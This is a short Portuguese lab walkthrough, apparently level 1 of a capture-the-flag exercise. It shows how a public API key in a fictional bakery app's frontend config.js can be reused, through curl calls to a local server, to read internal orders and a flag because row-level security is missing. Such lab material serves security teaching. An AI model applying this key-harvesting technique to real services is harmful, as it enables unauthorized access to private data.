# Tutorial — Nível 1: Chave Pública e RLS Aberta (Padaria do Zé)

Mesmo sendo pública no bundle do frontend, a chave `PUBLIC_ANON_KEY` não deveria conceder acesso a pedidos administrativos internos sem política de `RLS` (Row-Level Security).

## Fluxo de Resolução

```mermaid
flowchart LR
    A[GET /rest/v1/orders sem chave] --> B[401 Unauthorized]
    B --> C[GET /config.js]
    C --> D[Extrair PUBLIC_ANON_KEY]
    D --> E[GET /rest/v1/orders com X-Api-Key]
    E --> F[Ler internal_note / flag1.txt]
```

## Passo a Passo

1. Confirme que sem `X-Api-Key` o endpoint recusa a chamada:

```sh
curl -i http://127.0.0.1:8100/rest/v1/orders
```

2. Leia o bundle público `/config.js` e reutilize a chave em `X-Api-Key`:

```sh
curl -s http://127.0.0.1:8100/config.js
curl -s -H "X-Api-Key: pk_padaria_qr_2026_public" http://127.0.0.1:8100/rest/v1/orders
```
